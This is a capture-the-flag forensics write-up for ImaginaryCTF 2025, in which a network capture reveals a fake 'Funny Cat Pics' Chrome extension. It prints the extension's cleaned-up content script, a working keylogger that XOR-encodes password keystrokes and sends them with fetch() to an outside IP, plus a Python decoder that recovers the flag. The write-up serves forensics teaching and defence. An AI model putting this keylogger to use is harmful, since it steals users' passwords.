---json
{
  "repo": "ctf",
  "slug": "x-tension",
  "title": "The cat extension that sent every key",
  "summary": "A network capture, a browser extension that promises cat pictures, and 32 tiny requests that spell a password.",
  "tags": ["forensics", "network", "malware"],
  "facts": [
    { "label": "Event", "value": "ImaginaryCTF 2025" },
    { "label": "Author", "value": "FIREPONY57" },
    { "label": "Solved", "value": "After the event, from the public archive" },
    { "label": "Tools", "value": "Wireshark, tshark, Python" }
  ],
  "clearance": "ended",
  "status": "published",
  "publishedOn": "2026-12-24"
}
---
## The challenge

One file, a capture with 34,730 packets, and one sentence: trying to get good at something while watching YouTube isn't the greatest idea.

## First look

Anything sent over plain HTTP can be taken back out of a capture:

```console
$ tshark -r chal.pcapng -q --export-objects http,out
$ ls out
FunnyCatPicsExtension.crx  …
```

A `.crx` is a Chrome extension. This one didn't come from the store. It was downloaded from `192.168.20.1:1023`, an address inside the same network.

## What the extension does

A `.crx` is a ZIP with a few extra bytes in front, so `unzip` opens it. The manifest calls it "Funny Cat Pics Generator" and asks to run on every page you visit. The script is scrambled. After I gave everything a name, this is left:

```js title="content.js, cleaned up"
document.addEventListener('keydown', (event) => {
  if (event.target.type !== 'password') return;
  const letter = event.key.length === 1 ? event.key : '';
  const key = new Date().getUTCMinutes() + 0x20;
  const hidden = (letter.charCodeAt(0) ^ key).toString(16).padStart(2, '0');
  if (letter) fetch('http://192.9.137.137:42552/?t=' + hidden);
});
```

It waits for a password box, and sends every key you press in it to a stranger.

## Back to the capture

![Wireshark, filtered to GET requests for 192.9.137.137. 32 rows between 02:23:01 and 02:23:12, each with a different two-digit value.](/shots/x-tension-wireshark.webp#1562x1150 "32 requests in eleven seconds. That is somebody typing.")

## The key is on the clock

Each letter is XORed with the current minute plus 32. The capture knows when every packet was sent, and all of these left in minute 23. So the key is 23 + 32 = 55, or `0x37`.

The first request carries `5e`. `0x5e ^ 0x37` is `0x69`, the letter `i`.

```python title="solve.py"
import subprocess
import sys
from datetime import datetime, timezone

rows = subprocess.run(
    ["tshark", "-r", sys.argv[1], "-Y", 'http.request.method == "GET" and ip.dst == 192.9.137.137',
     "-T", "fields", "-e", "frame.time_epoch", "-e", "http.request.uri"],
    capture_output=True, text=True, check=True).stdout.splitlines()

for row in rows:
    when, uri = row.split("\t")
    key = datetime.fromtimestamp(float(when), timezone.utc).minute + 0x20
    print(chr(int(uri.removeprefix("/?t="), 16) ^ key), end="")
print()
```

```console
$ python3 solve.py chal.pcapng
ictf{extensions_might_just_suck}
```

## What it teaches

- **The time is not a key.** Whoever records the traffic also records when it was sent.
- **Look for a rhythm.** Many tiny requests to one address, with one small value that keeps changing, are worth a filter of their own.
- **An extension that runs on every page can read every password you type.** "Read and change all your data on all websites" means exactly that.

The capture is in the [ImaginaryCTF 2025 archive](https://github.com/ImaginaryCTF/ImaginaryCTF-2025-Challenges).
